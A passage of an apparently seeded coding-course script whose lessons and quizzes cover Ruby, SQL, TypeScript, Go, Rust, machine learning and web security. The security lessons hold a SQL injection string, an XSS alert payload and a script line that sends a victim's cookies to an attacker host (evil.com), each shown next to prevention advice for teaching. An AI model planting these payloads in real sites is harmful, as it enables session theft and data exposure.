    data: { languageId: ruby.id, title: "Control Flow & Methods", description: "Conditionals, loops, and methods", order: 2 },
  });

  await lesson(rubyM2.id, "Conditionals", 4, `# Conditionals in Ruby

## if / elsif / else

\`\`\`ruby
age = 18

if age >= 18
  puts "Adult"
elsif age >= 13
  puts "Teenager"
else
  puts "Child"
end
\`\`\`

## Unless (opposite of if)

\`\`\`ruby
logged_in = false
unless logged_in
  puts "Please log in"
end
\`\`\`

## One-line Conditionals

\`\`\`ruby
puts "Adult" if age >= 18
puts "Log in" unless logged_in
\`\`\`

## Case / When (like switch)

\`\`\`ruby
grade = "A"

case grade
when "A" then puts "Excellent"
when "B" then puts "Good"
when "C" then puts "Average"
else puts "Try harder"
end
\`\`\``, [
    { type: "quiz", prompt: "What is 'unless' in Ruby?", options: ["Same as if", "Opposite of if", "A loop", "Error handling"], answer: "Opposite of if" },
    { type: "fill-blank", prompt: "Ruby's switch statement uses: ____ variable", answer: "case" },
  ]);

  await lesson(rubyM2.id, "Methods", 5, `# Methods in Ruby

## Defining Methods

\`\`\`ruby
def greet(name)
  "Hello, #{name}!"  # Last expression is returned
end

puts greet("Alice")  # "Hello, Alice!"
\`\`\`

Ruby returns the last expression automatically — no \`return\` needed (but you can use it).

## Default Parameters

\`\`\`ruby
def greet(name = "World")
  "Hello, #{name}!"
end

greet        # "Hello, World!"
greet("Bob") # "Hello, Bob!"
\`\`\`

## Blocks

Blocks are chunks of code passed to methods:

\`\`\`ruby
3.times { puts "Hello!" }

[1, 2, 3].map { |n| n * 2 }  # [2, 4, 6]

[1, 2, 3, 4].select { |n| n.even? }  # [2, 4]
\`\`\``, [
    { type: "quiz", prompt: "Does Ruby require an explicit 'return' keyword?", options: ["Yes, always", "No, it returns the last expression", "Only in classes", "Only for strings"], answer: "No, it returns the last expression" },
    { type: "fill-blank", prompt: "To run code 3 times: 3.____ { puts 'Hi' }", answer: "times" },
  ]);

  console.log("  ✓ Ruby lessons seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     8b. SQL — FROM ABSOLUTE ZERO
     ═════════════════════════════════════════════════════════════════════════ */
  const sql = await prisma.language.create({
    data: {
      name: "SQL",
      slug: "sql",
      description: "Structured Query Language for managing and querying relational databases. SQL is essential for any developer working with data.",
      icon: "database",
      color: "#336791",
      difficulty: "beginner",
      order: 9,
      useCases: ["Database management", "Data analysis", "Business intelligence", "Backend development", "Reporting"],
      strengths: ["Universal database language", "Declarative syntax", "Powerful queries", "Industry standard", "Data manipulation"],
    },
  });

  const sqlM1 = await prisma.module.create({
    data: { languageId: sql.id, title: "SQL Basics", description: "Learn to query databases from scratch", order: 1 },
  });

  await lesson(sqlM1.id, "What is a Database?", 1, `# What is a Database?

A **database** is an organized collection of data stored electronically.

## Relational Databases

Data is stored in **tables** (like spreadsheets):

| id | name    | age | city     |
|----|---------|-----|----------|
| 1  | Alice   | 25  | Paris    |
| 2  | Bob     | 30  | London   |
| 3  | Charlie | 22  | New York |

- Each **row** is a record
- Each **column** is a field/attribute
- The **id** column uniquely identifies each row (primary key)

## What is SQL?

SQL (Structured Query Language) lets you:
- **SELECT** — Read data
- **INSERT** — Add data
- **UPDATE** — Change data
- **DELETE** — Remove data

These four operations are called **CRUD** (Create, Read, Update, Delete).`, [
    { type: "quiz", prompt: "What does SQL stand for?", options: ["Simple Query Language", "Structured Query Language", "Standard Question Language", "System Query Logic"], answer: "Structured Query Language" },
    { type: "quiz", prompt: "What does CRUD stand for?", options: ["Copy, Read, Upload, Delete", "Create, Read, Update, Delete", "Connect, Retrieve, Update, Destroy", "Create, Remove, Update, Display"], answer: "Create, Read, Update, Delete" },
    { type: "fill-blank", prompt: "Each row in a database table is called a ____", answer: "record" },
  ]);

  await lesson(sqlM1.id, "SELECT Queries", 2, `# SELECT — Reading Data

The SELECT statement retrieves data from a table.

## Basic SELECT

\`\`\`sql
SELECT * FROM users;
\`\`\`
\`*\` means "all columns".

## Selecting Specific Columns

\`\`\`sql
SELECT name, age FROM users;
\`\`\`

## WHERE — Filtering

\`\`\`sql
SELECT * FROM users WHERE age > 25;

SELECT name FROM users WHERE city = 'Paris';
\`\`\`

## ORDER BY — Sorting

\`\`\`sql
SELECT * FROM users ORDER BY age ASC;   -- Youngest first
SELECT * FROM users ORDER BY age DESC;  -- Oldest first
\`\`\`

## LIMIT

\`\`\`sql
SELECT * FROM users LIMIT 5;  -- Only first 5 rows
\`\`\`

## Combining

\`\`\`sql
SELECT name, age
FROM users
WHERE age >= 18
ORDER BY name ASC
LIMIT 10;
\`\`\``, [
    { type: "quiz", prompt: "What does SELECT * FROM users do?", options: ["Deletes all users", "Gets all columns from users table", "Creates a new user", "Updates all users"], answer: "Gets all columns from users table" },
    { type: "fill-blank", prompt: "To filter rows: SELECT * FROM users ____ age > 25", answer: "WHERE" },
    { type: "quiz", prompt: "What does ORDER BY age DESC do?", options: ["Sorts youngest first", "Sorts oldest first", "Filters by age", "Groups by age"], answer: "Sorts oldest first" },
  ]);

  await lesson(sqlM1.id, "INSERT, UPDATE, DELETE", 3, `# Modifying Data

## INSERT — Adding Rows

\`\`\`sql
INSERT INTO users (name, age, city)
VALUES ('Diana', 28, 'Berlin');
\`\`\`

## UPDATE — Changing Rows

\`\`\`sql
UPDATE users
SET age = 26
WHERE name = 'Alice';
\`\`\`

⚠️ Always use WHERE with UPDATE or you'll change every row!

## DELETE — Removing Rows

\`\`\`sql
DELETE FROM users WHERE id = 3;
\`\`\`

⚠️ Always use WHERE with DELETE or you'll delete everything!

## Creating Tables

\`\`\`sql
CREATE TABLE users (
  id INTEGER PRIMARY KEY,
  name TEXT NOT NULL,
  age INTEGER,
  city TEXT
);
\`\`\``, [
    { type: "quiz", prompt: "What happens if you run UPDATE without WHERE?", options: ["Nothing", "Error", "All rows get updated", "Only first row changes"], answer: "All rows get updated" },
    { type: "fill-blank", prompt: "To add a row: ____ INTO users (name) VALUES ('Alice')", answer: "INSERT" },
    { type: "quiz", prompt: "What keyword removes rows from a table?", options: ["REMOVE", "DROP", "DELETE", "ERASE"], answer: "DELETE" },
  ]);

  const sqlM2 = await prisma.module.create({
    data: { languageId: sql.id, title: "Intermediate SQL", description: "Joins, aggregations, and grouping", order: 2 },
  });

  await lesson(sqlM2.id, "JOINs", 4, `# JOINs — Combining Tables

## Why JOINs?

Data is often split across multiple tables. JOINs combine them.

**users** table:
| id | name  |
|----|-------|
| 1  | Alice |
| 2  | Bob   |

**orders** table:
| id | user_id | product |
|----|---------|---------|
| 1  | 1       | Laptop  |
| 2  | 1       | Mouse   |
| 3  | 2       | Keyboard|

## INNER JOIN

Returns only matching rows from both tables:

\`\`\`sql
SELECT users.name, orders.product
FROM users
INNER JOIN orders ON users.id = orders.user_id;
\`\`\`

Result:
| name  | product  |
|-------|----------|
| Alice | Laptop   |
| Alice | Mouse    |
| Bob   | Keyboard |

## LEFT JOIN

Returns all rows from the left table, even without matches:

\`\`\`sql
SELECT users.name, orders.product
FROM users
LEFT JOIN orders ON users.id = orders.user_id;
\`\`\``, [
    { type: "quiz", prompt: "What does INNER JOIN return?", options: ["All rows from both tables", "Only matching rows", "Only left table rows", "Only right table rows"], answer: "Only matching rows" },
    { type: "fill-blank", prompt: "SELECT * FROM users ____ JOIN orders ON users.id = orders.user_id", answer: "INNER" },
  ]);

  await lesson(sqlM2.id, "Aggregation & GROUP BY", 5, `# Aggregation Functions

## COUNT, SUM, AVG, MIN, MAX

\`\`\`sql
SELECT COUNT(*) FROM users;           -- Total rows
SELECT AVG(age) FROM users;           -- Average age
SELECT MAX(age) FROM users;           -- Oldest
SELECT MIN(age) FROM users;           -- Youngest
SELECT SUM(amount) FROM orders;       -- Total revenue
\`\`\`

## GROUP BY

Groups rows that share a value and aggregates per group:

\`\`\`sql
SELECT city, COUNT(*) as total
FROM users
GROUP BY city;
\`\`\`

Result:
| city     | total |
|----------|-------|
| Paris    | 3     |
| London   | 2     |
| New York | 5     |

## HAVING (WHERE for groups)

\`\`\`sql
SELECT city, COUNT(*) as total
FROM users
GROUP BY city
HAVING COUNT(*) > 2;
\`\`\``, [
    { type: "quiz", prompt: "What aggregate function counts rows?", options: ["SUM", "COUNT", "TOTAL", "NUM"], answer: "COUNT" },
    { type: "fill-blank", prompt: "To filter grouped results, use ____ instead of WHERE", answer: "HAVING" },
    { type: "quiz", prompt: "What does AVG do?", options: ["Counts rows", "Calculates average", "Finds maximum", "Sums all values"], answer: "Calculates average" },
  ]);

  console.log("  ✓ SQL lessons seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     8c. TypeScript — FROM ABSOLUTE ZERO
     ═════════════════════════════════════════════════════════════════════════ */
  const typescript = await prisma.language.create({
    data: {
      name: "TypeScript",
      slug: "typescript",
      description: "A typed superset of JavaScript that compiles to plain JavaScript. TypeScript adds optional static typing, classes, and interfaces.",
      icon: "typescript",
      color: "#3178C6",
      difficulty: "intermediate",
      order: 10,
      useCases: ["Web development", "Node.js backends", "React/Angular apps", "Enterprise applications", "API development"],
      strengths: ["Type safety", "Better IDE support", "Catch errors early", "JavaScript compatible", "Growing ecosystem"],
    },
  });

  const tsM1 = await prisma.module.create({
    data: { languageId: typescript.id, title: "TypeScript Basics", description: "Learn static typing with TypeScript", order: 1 },
  });

  await lesson(tsM1.id, "Why TypeScript?", 1, `# Why TypeScript?

TypeScript is JavaScript with **types**. It catches errors before your code runs.

## JavaScript vs TypeScript

JavaScript (no error until runtime):
\`\`\`javascript
function add(a, b) {
  return a + b;
}
add("5", 3); // "53" — probably not what you wanted!
\`\`\`

TypeScript (error at compile time):
\`\`\`typescript
function add(a: number, b: number): number {
  return a + b;
}
add("5", 3); // ❌ Error: string is not assignable to number
\`\`\`

## Basic Types

\`\`\`typescript
let name: string = "Alice";
let age: number = 25;
let isStudent: boolean = true;
let scores: number[] = [90, 85, 92];
\`\`\`

## Type Inference

TypeScript can often figure out types automatically:

\`\`\`typescript
let x = 10;      // TypeScript knows x is a number
let msg = "Hi";  // TypeScript knows msg is a string
\`\`\``, [
    { type: "quiz", prompt: "What does TypeScript add to JavaScript?", options: ["Speed", "Static types", "New syntax", "Database support"], answer: "Static types" },
    { type: "fill-blank", prompt: "To declare a number variable: let age: ____ = 25", answer: "number" },
    { type: "quiz", prompt: "When does TypeScript catch type errors?", options: ["At runtime", "At compile time", "Never", "Only in browsers"], answer: "At compile time" },
  ]);

  await lesson(tsM1.id, "Interfaces and Types", 2, `# Interfaces and Types

## Interfaces

Define the shape of an object:

\`\`\`typescript
interface User {
  id: number;
  name: string;
  email: string;
  age?: number;  // Optional (?)
}

const user: User = {
  id: 1,
  name: "Alice",
  email: "alice@example.com",
};
\`\`\`

## Type Aliases

\`\`\`typescript
type Status = "active" | "inactive" | "banned";

let userStatus: Status = "active";
userStatus = "banned";   // ✅
userStatus = "deleted";  // ❌ Error!
\`\`\`

## Union Types

\`\`\`typescript
let value: string | number;
value = "hello";  // ✅
value = 42;       // ✅
value = true;     // ❌
\`\`\`

## Generics

\`\`\`typescript
function getFirst<T>(arr: T[]): T {
  return arr[0];
}

getFirst<number>([1, 2, 3]);     // 1
getFirst<string>(["a", "b"]);    // "a"
\`\`\``, [
    { type: "quiz", prompt: "What does the ? after a property name mean in an interface?", options: ["Required", "Optional", "Nullable", "Private"], answer: "Optional" },
    { type: "fill-blank", prompt: "A union type uses the ____ symbol between types", answer: "|" },
    { type: "quiz", prompt: "What are generics used for?", options: ["Making code slower", "Reusable type-safe code", "Creating classes", "Error handling"], answer: "Reusable type-safe code" },
  ]);

  console.log("  ✓ TypeScript lessons seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     8d. Go — FROM ABSOLUTE ZERO
     ═════════════════════════════════════════════════════════════════════════ */
  const golang = await prisma.language.create({
    data: {
      name: "Go",
      slug: "go",
      description: "A fast, statically typed language created by Google. Go excels at building scalable web services, cloud tools, and concurrent applications.",
      icon: "go",
      color: "#00ADD8",
      difficulty: "intermediate",
      order: 11,
      useCases: ["Cloud services", "Web servers", "CLI tools", "Microservices", "DevOps tools"],
      strengths: ["Fast compilation", "Built-in concurrency", "Simple syntax", "Excellent tooling", "Great for servers"],
    },
  });

  const goM1 = await prisma.module.create({
    data: { languageId: golang.id, title: "Go Basics", description: "Learn the fundamentals of Go programming", order: 1 },
  });

  await lesson(goM1.id, "Hello Go", 1, `# Hello Go

Go (or Golang) is designed for simplicity and efficiency.

## Your First Go Program

\`\`\`go
package main

import "fmt"

func main() {
    fmt.Println("Hello, World!")
}
\`\`\`

Every Go program starts with \`package main\` and a \`main()\` function.

## Variables

\`\`\`go
// Explicit type
var name string = "Alice"
var age int = 25

// Short declaration (type inferred)
city := "Paris"
score := 95.5
\`\`\`

## Constants

\`\`\`go
const Pi = 3.14159
const AppName = "CodeLearn"
\`\`\``, [
    { type: "quiz", prompt: "What package must every Go program start with?", options: ["main", "go", "app", "fmt"], answer: "main" },
    { type: "fill-blank", prompt: "The short variable declaration operator in Go is ____", answer: ":=" },
    { type: "quiz", prompt: "What does fmt.Println do?", options: ["Reads input", "Formats text", "Prints a line", "Creates a file"], answer: "Prints a line" },
  ]);

  await lesson(goM1.id, "Functions and Control Flow", 2, `# Functions and Control Flow

## Functions

\`\`\`go
func add(a int, b int) int {
    return a + b
}

// Multiple return values
func divide(a, b float64) (float64, error) {
    if b == 0 {
        return 0, fmt.Errorf("cannot divide by zero")
    }
    return a / b, nil
}
\`\`\`

## If/Else

\`\`\`go
if age >= 18 {
    fmt.Println("Adult")
} else if age >= 13 {
    fmt.Println("Teen")
} else {
    fmt.Println("Child")
}
\`\`\`

## For Loop (the only loop in Go!)

\`\`\`go
// Classic for
for i := 0; i < 5; i++ {
    fmt.Println(i)
}

// While-style
count := 0
for count < 10 {
    count++
}

// Infinite loop
for {
    // runs forever until break
}
\`\`\``, [
    { type: "quiz", prompt: "How many loop types does Go have?", options: ["Three (for, while, do)", "Two (for, while)", "One (for)", "Four"], answer: "One (for)" },
    { type: "fill-blank", prompt: "Go functions can return ____ values", answer: "multiple" },
  ]);

  console.log("  ✓ Go lessons seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     8e. Rust — FROM ABSOLUTE ZERO
     ═════════════════════════════════════════════════════════════════════════ */
  const rust = await prisma.language.create({
    data: {
      name: "Rust",
      slug: "rust",
      description: "A systems programming language focused on safety, speed, and concurrency. Rust prevents memory bugs at compile time without a garbage collector.",
      icon: "rust",
      color: "#DEA584",
      difficulty: "advanced",
      order: 12,
      useCases: ["Systems programming", "WebAssembly", "Game engines", "Embedded systems", "CLI tools"],
      strengths: ["Memory safety", "Zero-cost abstractions", "No garbage collector", "Fearless concurrency", "Loved by developers"],
    },
  });

  const rustM1 = await prisma.module.create({
    data: { languageId: rust.id, title: "Rust Basics", description: "Learn the fundamentals of Rust", order: 1 },
  });

  await lesson(rustM1.id, "Hello Rust", 1, `# Hello Rust

Rust is designed for performance AND safety — a rare combination.

## Your First Rust Program

\`\`\`rust
fn main() {
    println!("Hello, World!");
}
\`\`\`

\`println!\` is a **macro** (note the \`!\`), not a regular function.

## Variables

Variables are **immutable by default** in Rust:

\`\`\`rust
let x = 5;        // Immutable
// x = 10;        // ❌ Error!

let mut y = 5;    // Mutable
y = 10;           // ✅ OK
\`\`\`

## Types

\`\`\`rust
let name: &str = "Alice";
let age: i32 = 25;
let pi: f64 = 3.14;
let active: bool = true;
\`\`\``, [
    { type: "quiz", prompt: "Are variables mutable or immutable by default in Rust?", options: ["Mutable", "Immutable", "It depends", "Neither"], answer: "Immutable" },
    { type: "fill-blank", prompt: "To make a variable mutable in Rust, use: let ____ x = 5", answer: "mut" },
    { type: "quiz", prompt: "What does the ! in println! indicate?", options: ["It's an error", "It's a macro", "It's optional", "It's a comment"], answer: "It's a macro" },
  ]);

  await lesson(rustM1.id, "Ownership — Rust's Superpower", 2, `# Ownership

Ownership is Rust's most unique feature. It ensures memory safety without a garbage collector.

## The Rules

1. Each value has exactly **one owner**
2. When the owner goes out of scope, the value is **dropped** (freed)
3. You can **borrow** (reference) a value without taking ownership

## Moving Ownership

\`\`\`rust
let s1 = String::from("hello");
let s2 = s1;  // Ownership MOVES to s2

// println!("{}", s1);  // ❌ Error: s1 is no longer valid!
println!("{}", s2);     // ✅ Works
\`\`\`

## Borrowing (References)

\`\`\`rust
fn print_length(s: &String) {
    println!("Length: {}", s.len());
}

let s = String::from("hello");
print_length(&s);  // Borrow with &
println!("{}", s);  // ✅ Still valid!
\`\`\`

## Mutable References

\`\`\`rust
fn add_world(s: &mut String) {
    s.push_str(", world!");
}

let mut s = String::from("hello");
add_world(&mut s);
// s is now "hello, world!"
\`\`\``, [
    { type: "quiz", prompt: "How many owners can a value have in Rust?", options: ["Unlimited", "Two", "Exactly one", "Zero"], answer: "Exactly one" },
    { type: "fill-blank", prompt: "To borrow a value without taking ownership, use the ____ symbol", answer: "&" },
    { type: "quiz", prompt: "What happens when a variable goes out of scope in Rust?", options: ["Nothing", "Garbage collected later", "Immediately dropped", "Causes an error"], answer: "Immediately dropped" },
  ]);

  console.log("  ✓ Rust lessons seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     8f. AI / Machine Learning — FROM ABSOLUTE ZERO
     ═════════════════════════════════════════════════════════════════════════ */
  const ai = await prisma.language.create({
    data: {
      name: "AI & Machine Learning",
      slug: "ai",
      description: "Learn the concepts and practice of Artificial Intelligence and Machine Learning. Understand how machines learn from data to make predictions.",
      icon: "brain",
      color: "#9B59B6",
      difficulty: "intermediate",
      order: 13,
      useCases: ["Image recognition", "Natural language processing", "Recommendation systems", "Autonomous vehicles", "Fraud detection"],
      strengths: ["High demand field", "Transforming industries", "Python-based", "Open-source tools", "Research-driven"],
    },
  });

  const aiM1 = await prisma.module.create({
    data: { languageId: ai.id, title: "AI Fundamentals", description: "Core concepts of AI and machine learning", order: 1 },
  });

  await lesson(aiM1.id, "What is AI?", 1, `# What is Artificial Intelligence?

## AI vs ML vs Deep Learning

- **Artificial Intelligence (AI)**: Machines that can perform tasks that normally require human intelligence
- **Machine Learning (ML)**: A subset of AI where machines learn patterns from data
- **Deep Learning (DL)**: A subset of ML using neural networks with many layers

Think of it like: AI > ML > Deep Learning

## Types of Machine Learning

### 1. Supervised Learning
The model learns from **labeled data** (input → known output).
- Example: Predicting house prices from features (size, location, rooms)
- Example: Email spam detection (spam or not spam)

### 2. Unsupervised Learning
The model finds **patterns in unlabeled data**.
- Example: Customer segmentation (grouping similar customers)
- Example: Anomaly detection

### 3. Reinforcement Learning
The model learns by **trial and error**, receiving rewards/penalties.
- Example: Game-playing AI (chess, Go)
- Example: Robot navigation`, [
    { type: "quiz", prompt: "What is the relationship between AI, ML, and Deep Learning?", options: ["They're the same", "AI contains ML which contains DL", "DL contains ML which contains AI", "They're unrelated"], answer: "AI contains ML which contains DL" },
    { type: "quiz", prompt: "When the model learns from labeled data, it's called:", options: ["Unsupervised learning", "Reinforcement learning", "Supervised learning", "Transfer learning"], answer: "Supervised learning" },
    { type: "fill-blank", prompt: "In reinforcement learning, the model learns by trial and ____", answer: "error" },
  ]);

  await lesson(aiM1.id, "Data and Features", 2, `# Data — The Fuel of ML

## Training Data

Machine learning models learn from data. The quality and quantity of your data determines how well the model performs.

## Features and Labels

- **Features**: Input variables the model uses to make predictions (X)
- **Labels**: The output variable the model predicts (y)

Example: Predicting house prices
| Size (ft²) | Rooms | Age | **Price** ($) |
|-------------|-------|-----|---------------|
| 1500        | 3     | 10  | **250,000**   |
| 2000        | 4     | 5   | **350,000**   |

Features: Size, Rooms, Age  
Label: Price

## Data Preprocessing

Before training, data needs cleaning:

1. **Handle missing values** — Fill with average, median, or drop rows
2. **Normalize/scale** — Put features on similar scales (0-1 or standard deviation)
3. **Encode categories** — Convert text to numbers (e.g., "red"=0, "blue"=1)
4. **Split data** — Training set (80%) and test set (20%)

## Python Example

\`\`\`python
from sklearn.model_selection import train_test_split

X_train, X_test, y_train, y_test = train_test_split(
    features, labels, test_size=0.2, random_state=42
)
\`\`\``, [
    { type: "quiz", prompt: "What are 'features' in machine learning?", options: ["Output predictions", "Input variables", "Model parameters", "Training algorithms"], answer: "Input variables" },
    { type: "fill-blank", prompt: "You should split data into training set and ____ set", answer: "test" },
    { type: "quiz", prompt: "Why normalize features?", options: ["Make data smaller", "Put features on similar scales", "Remove outliers", "Speed up storage"], answer: "Put features on similar scales" },
  ]);

  await lesson(aiM1.id, "Your First ML Model", 3, `# Your First Machine Learning Model

Let's build a simple model with Python and scikit-learn.

## Linear Regression

The simplest ML algorithm — draws a line through data to predict values.

\`\`\`python
from sklearn.linear_model import LinearRegression
from sklearn.model_selection import train_test_split
import numpy as np

# Example data: study hours → exam score
hours = np.array([1, 2, 3, 4, 5, 6, 7, 8]).reshape(-1, 1)
scores = np.array([40, 50, 55, 65, 70, 75, 85, 90])

# Split into train/test
X_train, X_test, y_train, y_test = train_test_split(
    hours, scores, test_size=0.2, random_state=42
)

# Create and train the model
model = LinearRegression()
model.fit(X_train, y_train)

# Predict
prediction = model.predict([[9]])  # Predict score for 9 hours
print(f"Predicted score for 9 hours: {prediction[0]:.1f}")

# Evaluate
accuracy = model.score(X_test, y_test)
print(f"Model accuracy (R²): {accuracy:.2f}")
\`\`\`

## Key Steps

1. **Get data** — Features (X) and labels (y)
2. **Split data** — Training and testing sets
3. **Choose a model** — Linear Regression, Decision Tree, etc.
4. **Train** — \`model.fit(X_train, y_train)\`
5. **Predict** — \`model.predict(X_new)\`
6. **Evaluate** — Check accuracy on test set`, [
    { type: "quiz", prompt: "What does model.fit() do?", options: ["Tests the model", "Trains the model", "Creates a model", "Saves the model"], answer: "Trains the model" },
    { type: "fill-blank", prompt: "To make predictions with a trained model: model.____(X_new)", answer: "predict" },
    { type: "quiz", prompt: "What is Linear Regression?", options: ["A classification algorithm", "A line-fitting algorithm for predictions", "A clustering algorithm", "A neural network"], answer: "A line-fitting algorithm for predictions" },
  ]);

  console.log("  ✓ AI & ML lessons seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     8g. SECURITY & HACKING — FROM ABSOLUTE ZERO
     ═════════════════════════════════════════════════════════════════════════ */
  const security = await prisma.language.create({
    data: {
      name: "Security & Ethical Hacking",
      slug: "security",
      description: "Learn cybersecurity concepts, common vulnerabilities, and how to protect systems. Essential knowledge for every developer.",
      icon: "shield",
      color: "#E74C3C",
      difficulty: "intermediate",
      order: 14,
      useCases: ["Web application security", "Penetration testing", "Security auditing", "Incident response", "Secure coding"],
      strengths: ["High demand", "Critical skill", "Protect users", "Ethical hacking careers", "Industry certifications"],
    },
  });

  const secM1 = await prisma.module.create({
    data: { languageId: security.id, title: "Security Fundamentals", description: "Core cybersecurity concepts every developer must know", order: 1 },
  });

  await lesson(secM1.id, "Why Security Matters", 1, `# Why Security Matters

## The Cost of Insecurity

- Data breaches cost companies millions of dollars
- Personal data of millions gets exposed
- Companies lose customer trust
- Legal penalties (GDPR fines, etc.)

## The CIA Triad

The three pillars of information security:

1. **Confidentiality** — Only authorized people can access data
2. **Integrity** — Data cannot be tampered with
3. **Availability** — Systems are accessible when needed

## Common Threat Categories

| Threat | Description |
|--------|-------------|
| **Phishing** | Tricking users into revealing credentials |
| **Malware** | Malicious software (viruses, ransomware) |
| **Injection** | Inserting malicious code into applications |
| **XSS** | Running scripts in other users' browsers |
| **DDoS** | Overwhelming servers with traffic |
| **MITM** | Intercepting communications |`, [
    { type: "quiz", prompt: "What does CIA stand for in cybersecurity?", options: ["Central Intelligence Agency", "Confidentiality, Integrity, Availability", "Code, Infrastructure, Access", "Computer Information Architecture"], answer: "Confidentiality, Integrity, Availability" },
    { type: "quiz", prompt: "What is phishing?", options: ["A type of malware", "Tricking users into revealing credentials", "A denial of service attack", "Intercepting data"], answer: "Tricking users into revealing credentials" },
    { type: "fill-blank", prompt: "The three pillars are Confidentiality, ____, and Availability", answer: "Integrity" },
  ]);

  await lesson(secM1.id, "OWASP Top 10", 2, `# OWASP Top 10

The OWASP Top 10 is the most important web security awareness document. It represents the most critical security risks.

## 1. Broken Access Control
Users can act outside their intended permissions.
\`\`\`
❌ GET /api/users/123/profile  (anyone can access any user's profile)
✅ Check that the requesting user owns the resource
\`\`\`

## 2. Cryptographic Failures
Sensitive data exposed due to weak/missing encryption.
- Store passwords with bcrypt, NOT plain text
- Use HTTPS everywhere
- Don't expose API keys in frontend code

## 3. Injection (SQL, XSS, Command)

**SQL Injection**:
\`\`\`sql
-- User types: ' OR 1=1 --
SELECT * FROM users WHERE name = '' OR 1=1 --'
-- Returns ALL users!
\`\`\`

**Prevention**: Always use parameterized queries:
\`\`\`javascript
// ❌ NEVER concatenate user input
db.query("SELECT * FROM users WHERE id = " + userId);

// ✅ Use parameterized queries
db.query("SELECT * FROM users WHERE id = $1", [userId]);
\`\`\`

## 4. Cross-Site Scripting (XSS)

Attacker injects scripts into web pages viewed by other users:
\`\`\`html
<!-- Attacker posts this as a comment -->
<script>document.location='https://evil.com/?c='+document.cookie</script>
\`\`\`

**Prevention**: Always escape/sanitize user output.

## 5. Security Misconfiguration
- Default credentials left unchanged
- Unnecessary features enabled
- Missing security headers
- Verbose error messages revealing system info`, [
    { type: "quiz", prompt: "What is SQL Injection?", options: ["Adding SQL to a database", "Inserting malicious SQL through user input", "A database backup method", "A SQL optimization technique"], answer: "Inserting malicious SQL through user input" },
    { type: "quiz", prompt: "How do you prevent SQL injection?", options: ["String concatenation", "Parameterized queries", "Longer passwords", "HTTPS"], answer: "Parameterized queries" },
    { type: "fill-blank", prompt: "Always store passwords with ____, never as plain text", answer: "bcrypt" },
  ]);

  await lesson(secM1.id, "Authentication & Passwords", 3, `# Authentication Security

## Password Storage

**NEVER store plain text passwords!**

\`\`\`javascript
// ❌ TERRIBLE
const password = "mypassword123";
db.save({ password: password });

// ✅ CORRECT: Hash with bcrypt
const bcrypt = require('bcryptjs');
const hash = await bcrypt.hash(password, 12);
db.save({ password: hash });

// Verify
const isValid = await bcrypt.compare(userInput, hash);
\`\`\`

## JWT (JSON Web Tokens)

JWTs are used for stateless authentication:

1. User logs in → server creates a JWT
2. JWT is sent with every request
3. Server verifies the JWT signature

\`\`\`
Header.Payload.Signature
eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiYWxpY2UifQ.signature
\`\`\`

## Best Practices

- ✅ Enforce strong passwords (minimum 8 chars, mixed case)
- ✅ Implement rate limiting on login
- ✅ Use multi-factor authentication (MFA)
- ✅ Set token expiration (don't use forever-tokens)
- ✅ Use HTTPS everywhere
- ❌ Don't store tokens in localStorage for sensitive apps
- ❌ Don't send passwords in URLs`, [
    { type: "quiz", prompt: "How should passwords be stored?", options: ["Plain text", "Encrypted", "Hashed with bcrypt", "Base64 encoded"], answer: "Hashed with bcrypt" },
    { type: "fill-blank", prompt: "JWT stands for JSON Web ____", answer: "Token" },
    { type: "quiz", prompt: "What is rate limiting used for?", options: ["Speeding up requests", "Preventing brute force attacks", "Caching data", "Encrypting passwords"], answer: "Preventing brute force attacks" },
  ]);

  const secM2 = await prisma.module.create({
    data: { languageId: security.id, title: "Attack & Defense", description: "Common attack patterns and how to defend against them", order: 2 },
  });

  await lesson(secM2.id, "Cross-Site Scripting (XSS) Deep Dive", 4, `# Cross-Site Scripting (XSS)

XSS is one of the most common web vulnerabilities. It allows attackers to run JavaScript in other users' browsers.

## Types of XSS

### 1. Stored XSS (Persistent)
Malicious script is stored in the database and shown to all users.
- Example: A comment field that doesn't sanitize input
- The script runs every time someone views the page

### 2. Reflected XSS
Malicious script is embedded in a URL and reflected back.
\`\`\`
https://example.com/search?q=<script>alert('XSS')</script>
\`\`\`

### 3. DOM-Based XSS
The attack happens entirely in the browser via JavaScript manipulation.

## Prevention

\`\`\`javascript
// ❌ Dangerous: directly inserting user input
element.innerHTML = userInput;

// ✅ Safe: use textContent (no HTML parsing)
element.textContent = userInput;

// ✅ In React: JSX auto-escapes by default
<p>{userInput}</p>  // Safe!

// ❌ But dangerouslySetInnerHTML is dangerous:
<div dangerouslySetInnerHTML={{__html: userInput}} />  // ❌
\`\`\`

## Content Security Policy (CSP)

Use CSP headers to restrict where scripts can load from:
\`\`\`
Content-Security-Policy: script-src 'self'; object-src 'none'
\`\`\``, [
    { type: "quiz", prompt: "Which XSS type stores the malicious script in the database?", options: ["Reflected", "Stored", "DOM-based", "Blind"], answer: "Stored" },
    { type: "fill-blank", prompt: "In JavaScript, use element.____ to safely set text content", answer: "textContent" },
    { type: "quiz", prompt: "Does React's JSX auto-escape user input by default?", options: ["No", "Yes", "Only for numbers", "Only with a plugin"], answer: "Yes" },
  ]);

  await lesson(secM2.id, "Network Security Basics", 5, `# Network Security

## HTTPS

HTTPS encrypts data between browser and server using TLS.

Without HTTPS:
\`\`\`
Browser → [password: "abc123"] → Server
        ↑ Anyone on the network can read this!
\`\`\`

With HTTPS:
\`\`\`
Browser → [encrypted gibberish] → Server
        ↑ Even if intercepted, it's unreadable
\`\`\`

## CORS (Cross-Origin Resource Sharing)

CORS controls which websites can make requests to your API.

\`\`\`javascript
// Only allow your frontend
app.use(cors({
  origin: "https://yoursite.com",
  methods: ["GET", "POST"],
  credentials: true,
}));
\`\`\`

## Security Headers

\`\`\`javascript
// Using helmet.js (Express middleware)
const helmet = require('helmet');
app.use(helmet());

// This sets many headers including:
// X-Content-Type-Options: nosniff
// X-Frame-Options: DENY
// Strict-Transport-Security: max-age=...
\`\`\`

## Rate Limiting

Prevent brute force and DDoS attacks:

\`\`\`javascript
const rateLimit = require('express-rate-limit');

const limiter = rateLimit({
  windowMs: 15 * 60 * 1000, // 15 minutes
  max: 100, // max 100 requests per window
});

app.use(limiter);
\`\`\``, [
